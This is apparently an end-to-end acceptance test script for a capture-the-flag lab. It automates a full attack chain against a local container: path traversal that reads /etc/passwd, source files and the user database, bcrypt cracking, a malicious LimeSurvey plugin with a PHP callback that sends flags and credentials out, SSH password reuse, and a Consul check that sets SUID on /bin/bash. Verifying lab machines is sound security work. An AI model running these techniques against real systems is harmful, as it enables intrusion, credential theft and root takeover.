#!/usr/bin/env python3
"""Full fresh-target player-path acceptance for Heal: Web -> User -> Root."""

from __future__ import annotations

import base64
import bcrypt
import json
import os
import re
import sqlite3
import subprocess
import tempfile
import threading
import time
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import requests

ROOT = Path(__file__).resolve().parents[3]
FLAGS = json.loads((ROOT / "labs/heal/flags/releases/0.1.0.json").read_text(encoding="utf-8"))["flags"]
WORDLIST = Path(__file__).with_name("wordlist.txt")
FIXTURE = Path(__file__).with_name("fixtures") / "MassAction"

WEB = "http://heal.ttp"
API = "http://api.heal.ttp"
SURVEY = "http://take-survey.heal.ttp"
SSH_PORT = int(os.environ.get("HEAL_SSH_PORT", "12222"))
CONTAINER = os.environ.get("HEAL_CONTAINER", "heal-e2e")


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def recover_bcrypt_password(password_digest: str) -> str:
    """Audit the recovered Rails bcrypt digest against the controlled wordlist."""
    digest = password_digest.encode("ascii")
    for candidate in WORDLIST.read_text(encoding="utf-8").splitlines():
        candidate = candidate.strip()
        if candidate and bcrypt.checkpw(candidate.encode("utf-8"), digest):
            return candidate
    raise AssertionError("The Rails bcrypt hash was not recovered with the audit wordlist")


def csrf_token(html: str, cookies=None) -> str:
    for tag in re.findall(r"<input\b[^>]*>", html, re.I):
        if not re.search(r'name=["\']YII_CSRF_TOKEN["\']', tag, re.I):
            continue
        match = re.search(r'value=["\']([^"\']+)["\']', tag, re.I)
        if match:
            return match.group(1)
    if cookies is not None:
        cookie_token = cookies.get("YII_CSRF_TOKEN")
        if cookie_token:
            return cookie_token
    raise AssertionError("LimeSurvey CSRF token missing from login form and session cookie")


def ssh(command: str, password: str) -> str:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run(
        [
            "sshpass", "-e", "ssh", "-T", "-p", str(SSH_PORT),
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=8",
            "ron@127.0.0.1", command,
        ],
        env=env,
        text=True,
        capture_output=True,
        timeout=35,
    )
    if result.returncode != 0:
        raise AssertionError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout.strip()


def register_service_check(check_id: str, args: list[str], password: str) -> str:
    # Consul 1.19.2 defaults an omitted service ID to the service name.
    service_id = "malicious_service"
    service = {
        "Name": "malicious_service",
        "Address": "127.0.0.1",
        "Port": 1234,
        "Check": {
            "Args": args,
            "Interval": "10s",
        },
    }
    payload = base64.b64encode(json.dumps(service).encode("utf-8")).decode("ascii")
    register = (
        "printf %s " + payload
        + " | base64 -d | curl -fsS -X PUT "
        + "-H 'Content-Type: application/json' --data-binary @- "
        + "'http://127.0.0.1:8500/v1/agent/service/register' >/dev/null"
    )
    ssh(register, password)

    started = time.monotonic()
    last_status = "not registered"
    last_output = ""
    try:
        # A newly registered check is initially critical until its first
        # scheduled execution. The original interval is ten seconds.
        for _ in range(35):
            checks = json.loads(ssh("curl -fsS http://127.0.0.1:8500/v1/agent/checks", password))
            match = next((item for item in checks.values() if item.get("ServiceID") == service_id), None)
            if match:
                last_status = str(match.get("Status", "unknown"))
                last_output = str(match.get("Output", "")).strip()
                if last_status == "passing":
                    return last_output
                if last_status in ("critical", "warning") and time.monotonic() - started >= 12:
                    raise AssertionError(
                        "Consul Check.Args did not pass after the first scheduled run; "
                        + "status=" + last_status + "; output=" + last_output
                    )
            time.sleep(1)
        raise AssertionError(
            "Consul service check did not reach passing; status="
            + last_status + "; output=" + last_output
        )
    finally:
        deregister = (
            "curl -fsS -X PUT http://127.0.0.1:8500/v1/agent/service/deregister/"
            + service_id + " >/dev/null"
        )
        ssh(deregister, password)


def main() -> None:
    # Recon starts with the default HTTP host, then follows the business site.
    redirect = requests.get("http://127.0.0.1/", allow_redirects=False, timeout=15)
    require(redirect.status_code in (301, 302), "Default HTTP host did not redirect")
    require("heal.ttp" in redirect.headers.get("Location", ""), "Initial redirect did not reveal heal.ttp")

    home = requests.get(WEB, timeout=30)
    require(home.status_code == 200 and "Fast Resume Builder" in home.text, "Resume Builder frontend is unavailable")

    # Inspect the real CRA development assets to discover the API and survey hosts.
    source_maps = []
    source_map_paths = (
        "/static/js/bundle.js.map",
        "/static/js/0.chunk.js.map",
        "/static/js/main.chunk.js.map",
        "/static/js/main.js.map",
    )
    for path in source_map_paths:
        response = requests.get(WEB + path, timeout=30)
        if response.status_code == 200 and "sourcesContent" in response.text:
            source_maps.append(response.text)
    require(bool(source_maps), "Create React App source maps were not exposed")
    source_content = "\\n".join(source_maps)
    require("api.heal.ttp" in source_content, "Frontend source maps did not reveal the Rails API hostname")
    require("take-survey.heal.ttp" in source_content, "Frontend source maps did not reveal the survey hostname")

    survey_id = 552933
    survey_page = requests.get(
        SURVEY + "/index.php/" + str(survey_id) + "?lang=en",
        timeout=30,
    )
    require(
        survey_page.status_code == 200
        and "Make PDF" in survey_page.text
        and "PNG export better?" in survey_page.text,
        "Imported LimeSurvey survey did not render its seeded title",
    )

    # Register normally and use the same resume export/download workflow as the UI.
    app = requests.Session()
    signup = app.post(
        API + "/signup",
        json={
            "username": "heal-e2e",
            "email": "heal-e2e@example.test",
            "password": "Heal-E2E-2026!",
        },
        timeout=20,
    )
    require(signup.status_code == 201, "Normal account registration failed")
    token = signup.json()["token"]
    token_header_segment, token_payload_segment, _ = token.split(".")
    token_header = json.loads(
        base64.urlsafe_b64decode(token_header_segment + "=" * (-len(token_header_segment) % 4))
    )
    token_payload = json.loads(
        base64.urlsafe_b64decode(token_payload_segment + "=" * (-len(token_payload_segment) % 4))
    )
    require(
        token_header.get("alg") == "HS256"
        and token_payload == {"user_id": signup.json()["user"]["id"]},
        "Application-issued JWT did not match the original HS256 user_id-only claim shape",
    )
    auth = {"Authorization": "Bearer " + token}

    unauthenticated_download = app.get(
        API + "/download",
        params={"filename": "/etc/passwd"},
        timeout=20,
    )
    require(
        unauthenticated_download.status_code == 401
        and unauthenticated_download.json().get("errors") == "Invalid token",
        "Unauthenticated Rails download did not return the original Invalid token response",
    )
    missing_export = app.get(
        API + "/download",
        params={"filename": "missing-heal-e2e-export.pdf"},
        headers=auth,
        timeout=20,
    )
    require(
        missing_export.status_code == 404
        and missing_export.json().get("errors") == "File not found",
        "Missing resume export did not return the original JSON 404 response",
    )

    package_disclosure = app.get(
        API + "/download",
        params={"filename": "/home/ralph/resume-builder/package.json"},
        headers=auth,
        timeout=20,
    )
    require(
        package_disclosure.status_code == 200
        and '"react": "18.3.1"' in package_disclosure.text,
        "The original frontend package manifest was not readable through the Rails download route",
    )

    application_source = app.get(
        API + "/download",
        params={"filename": "../../config/application.rb"},
        headers=auth,
        timeout=20,
    )
    require(
        application_source.status_code == 200
        and "module ResumeApi" in application_source.text,
        "Rails application source did not expose the original ResumeApi module",
    )
    controller_source = app.get(
        API + "/download",
        params={"filename": "../../app/controllers/exports_controller.rb"},
        headers=auth,
        timeout=20,
    )
    require(
        controller_source.status_code == 200
        and "class ExportsController" in controller_source.text
        and "get_mime_type" in controller_source.text,
        "Rails export controller source did not match the original disclosed application",
    )

    export = app.post(
        API + "/exports",
        headers=auth,
        json={
            "format": "pdf",
            "content": "<html><body><h1>Heal E2E Resume</h1><p>Normal export workflow</p></body></html>",
        },
        timeout=60,
    )
    require(export.status_code == 201, "Normal resume PDF export failed")
    filename = export.json()["filename"]
    pdf = app.get(API + "/download", params={"filename": filename}, headers=auth, timeout=30)
    require(pdf.status_code == 200 and pdf.content.startswith(b"%PDF"), "Normal PDF download failed")

    # The authenticated download route joins the supplied filename without a
    # containment check. Verify that it discloses the actual SQLite database.
    database = app.get(
        API + "/download",
        params={"filename": "../../storage/development.sqlite3"},
        headers=auth,
        timeout=30,
    )
    require(database.status_code == 200 and database.content.startswith(b"SQLite format 3"),
            "Authenticated path traversal did not disclose the SQLite database")

    with tempfile.TemporaryDirectory(prefix="heal-e2e-") as temp_dir:
        database_path = Path(temp_dir) / "development.sqlite3"
        database_path.write_bytes(database.content)
        connection = sqlite3.connect(str(database_path))
        row = connection.execute(
            "SELECT password_digest FROM users WHERE username = ?",
            ("ralph",),
        ).fetchone()
        connection.close()
        require(row is not None, "The disclosed database did not contain the Ralph account")

        recovered_password = recover_bcrypt_password(row[0])

    # Authenticate to the real LimeSurvey administrator interface.
    survey_session = requests.Session()
    login_url = SURVEY + "/index.php/admin/authentication/sa/login"
    login_page = None
    form_open = None
    input_names = []
    # On a fresh LimeSurvey install, the first request can activate Authdb;
    # the plugin is loaded by the following request in the same cookie session.
    for _ in range(2):
        login_page = survey_session.get(login_url, timeout=30)
        form_open = re.search(r'<form\b[^>]*id=["\']loginform["\']', login_page.text, re.I)
        input_names = re.findall(r'<input\b[^>]*\bname=["\']([^"\']+)["\']', login_page.text, re.I)
        if (
            login_page.status_code == 200
            and form_open is not None
            and {"user", "password"}.issubset(set(input_names))
        ):
            break
    else:
        forms = re.findall(r"<form\b[^>]*>.*?</form>", login_page.text, re.I | re.S)
        form_summaries = [" ".join(form[:1800].split()) for form in forms[:4]]
        raise AssertionError(
            "LimeSurvey login page did not render the expected Authdb form after its initialization request: "
            + f"status={login_page.status_code}, url={login_page.url}, "
            + f"cookies={sorted(survey_session.cookies.keys())}, "
            + f"input_names={input_names}, forms={form_summaries}, "
            + f"title={re.search(r'<title[^>]*>(.*?)</title>', login_page.text, re.I | re.S).group(1) if re.search(r'<title[^>]*>(.*?)</title>', login_page.text, re.I | re.S) else 'missing'}"
        )
    login = survey_session.post(
        login_url,
        data={
            "user": "ralph",
            "password": recovered_password,
            "authMethod": "Authdb",
            "loginlang": "en",
            "action": "login",
            "login_submit": "login",
            "YII_CSRF_TOKEN": csrf_token(login_page.text, survey_session.cookies),
        },
        allow_redirects=True,
        timeout=30,
    )
    require(login.status_code == 200, "LimeSurvey administrator authentication failed")
    manager_url = SURVEY + "/index.php/admin/pluginmanager?sa=index&pageSize=100"
    manager = survey_session.get(manager_url, timeout=30)
    require(
        manager.status_code == 200
        and re.search(r'<form\b[^>]*id=["\']loginform["\']', manager.text, re.I) is None,
        "Recovered Rails password did not establish a LimeSurvey administrator session",
    )

    # Upload and install the original plugin package through LimeSurvey's
    # PluginManager, then activate the installed plugin from its real grid row.
    callback_gateway = subprocess.run(
        ["docker", "inspect", "--format={{range .NetworkSettings.Networks}}{{.Gateway}}{{end}}", CONTAINER],
        text=True,
        capture_output=True,
        check=True,
        timeout=15,
    ).stdout.strip()
    require(bool(callback_gateway), "Could not determine the Docker bridge gateway")

    received_proofs = []

    class ProofHandler(BaseHTTPRequestHandler):
        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            received_proofs.append(json.loads(self.rfile.read(length).decode("utf-8")))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, format, *args):
            return

    callback_server = HTTPServer(("0.0.0.0", 0), ProofHandler)
    callback_port = callback_server.server_address[1]
    callback_thread = threading.Thread(target=callback_server.serve_forever, daemon=True)
    callback_thread.start()

    php_payload = (FIXTURE / "php-rev.php").read_text(encoding="utf-8")
    php_payload = php_payload.replace(
        "__CALLBACK_URL__",
        f"http://{callback_gateway}:{callback_port}/",
    )
    plugin_zip = Path(tempfile.gettempdir()) / "MassAction.zip"
    with zipfile.ZipFile(plugin_zip, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.write(FIXTURE / "config.xml", "config.xml")
        archive.writestr("php-rev.php", php_payload)

    manager_url = SURVEY + "/index.php/admin/pluginmanager?sa=index&pageSize=100"
    manager = survey_session.get(manager_url, timeout=30)
    with plugin_zip.open("rb") as plugin_file:
        upload = survey_session.post(
            SURVEY + "/index.php/admin/pluginmanager?sa=upload",
            data={
                "YII_CSRF_TOKEN": csrf_token(manager.text, survey_session.cookies),
                "lid": "$lid",
                "action": "templateupload",
            },
            files={"the_file": ("MassAction.zip", plugin_file, "application/zip")},
            allow_redirects=True,
            timeout=60,
        )
    require(upload.status_code == 200, "LimeSurvey rejected the original-style plugin ZIP upload")

    confirm = survey_session.get(
        SURVEY + "/index.php/admin/pluginmanager?sa=uploadConfirm",
        timeout=30,
    )
    require("MassAction" in confirm.text, "LimeSurvey did not parse the original plugin metadata")

    install_action = SURVEY + "/index.php/admin/pluginmanager?sa=installUploadedPlugin"
    require(
        re.search(r'<form\b[^>]*action=["\'][^"\']*installUploadedPlugin', confirm.text, re.I) is not None,
        "LimeSurvey upload confirmation did not expose its native install form",
    )
    install = survey_session.post(
        install_action,
        data={
            "YII_CSRF_TOKEN": csrf_token(confirm.text, survey_session.cookies),
            "isUpdate": "false",
        },
        allow_redirects=True,
        timeout=60,
    )
    require(install.status_code == 200, "LimeSurvey plugin installation request failed")

    manager = survey_session.get(manager_url, timeout=30)
    plugin_id = None
    for row in manager.text.split("</tr>"):
        if "MassAction" not in row:
            continue
        for marker in ('data-id="', "data-id='"):
            position = row.find(marker)
            if position >= 0:
                value_start = position + len(marker)
                value_end = row.find(marker[-1], value_start)
                if value_end > value_start:
                    plugin_id = row[value_start:value_end]
                    break
        if plugin_id:
            break
    require(plugin_id is not None, "Installed MassAction plugin was not present in the PluginManager grid; install_status=" + str(install.status_code) + "; install_url=" + str(install.url) + "; manager_status=" + str(manager.status_code) + "; manager_url=" + str(manager.url))

    activation = survey_session.post(
        SURVEY + "/index.php/admin/pluginmanager?sa=activate",
        data={
            "YII_CSRF_TOKEN": csrf_token(manager.text),
            "pluginId": plugin_id,
        },
        allow_redirects=True,
        timeout=60,
    )
    require(activation.status_code == 200, "LimeSurvey plugin activation request failed")
    manager = survey_session.get(manager_url, timeout=30)
    active_row = None
    for row in manager.text.split("</tr>"):
        if "MassAction" in row and plugin_id in row:
            active_row = row
            break
    require(active_row is not None, "Activated plugin row disappeared from PluginManager")
    require(
        "ri-checkbox-blank-circle-fill" in active_row,
        "LimeSurvey did not mark MassAction as active",
    )

    php_endpoint = SURVEY + "/upload/plugins/MassAction/php-rev.php"
    proof_response = requests.get(php_endpoint, timeout=30)
    require(proof_response.status_code == 200, "Installed PHP file was not directly reachable")
    deadline = time.monotonic() + 20
    while not received_proofs and time.monotonic() < deadline:
        time.sleep(0.2)
    callback_server.shutdown()
    callback_server.server_close()
    require(bool(received_proofs), "Uploaded PHP file did not call back to the external acceptance client")

    proof = received_proofs[0]
    require(int(proof.get("effective_uid", -1)) == 33, "Uploaded PHP file did not execute as www-data")
    require(proof.get("web_flag", "").strip() == FLAGS["web"], "Web Flag did not match the release manifest")
    config = proof.get("config", "")
    password_marker = "'password' => '"
    _, separator, password_value = config.partition(password_marker)
    require(bool(separator), "LimeSurvey config was not readable by the www-data PHP process")
    db_password = password_value.split("'", 1)[0]

    # The survey database credential is reused by the normal Linux SSH account.
    user_flag = ssh("cat /home/ron/user.txt", db_password)
    require(user_flag == FLAGS["user"], "SSH User flag did not match the release manifest")

    consul_config = ssh("cat /etc/consul.d/heal.hcl", db_password)
    require("enable_script_checks = true" in consul_config, "Consul script checks were not enabled")
    require('acl_datacenter = "heal-server"' in consul_config, "Consul ACL datacenter setting was not present")
    require('acl_default_policy = "allow"' in consul_config, "Consul anonymous ACL policy was not permissive")
    encrypt_line = next(
        (line.strip() for line in consul_config.splitlines() if line.strip().startswith("encrypt =")),
        "",
    )
    require(bool(encrypt_line), "Consul gossip encryption key was not found in its configuration")
    consul_key = encrypt_line.split("=", 1)[1].strip().strip('"')
    require(len(base64.b64decode(consul_key, validate=True)) == 32,
            "Consul gossip encryption key was not a valid 32-byte base64 key")

    # Verify the original privilege transition rather than reading protected
    # data through Consul: the Agent changes Bash mode, then ron invokes -p.
    initial_bash_mode = ssh("stat -c %a /bin/bash", db_password)
    require(initial_bash_mode == "755", "Bash must start without its SUID bit")

    ron_uid = ssh("id -u", db_password)
    require(ron_uid != "0", "The SSH session unexpectedly starts as root")

    register_service_check("setuid-bash", ["chmod", "u+s", "/bin/bash"], db_password)
    suid_bash_mode = ssh("stat -c %a /bin/bash", db_password)
    require(suid_bash_mode == "4755", "Consul Check.Args did not set the SUID bit on Bash")

    identity = ssh("/bin/bash -p -c 'id -ru; id -u'", db_password)
    identity_lines = identity.splitlines()
    require(
        identity_lines == [ron_uid, "0"],
        "ron did not obtain effective UID 0 through the SUID Bash transition: " + repr(identity_lines),
    )

    print("PASS: fresh-target Heal path from business reconnaissance through Web, SSH User, and SUID Bash effective UID 0.")
    print("PASS: Web/User Flags match the player-path manifest; Root Flag file integrity is checked separately by service acceptance.")


if __name__ == "__main__":
    main()
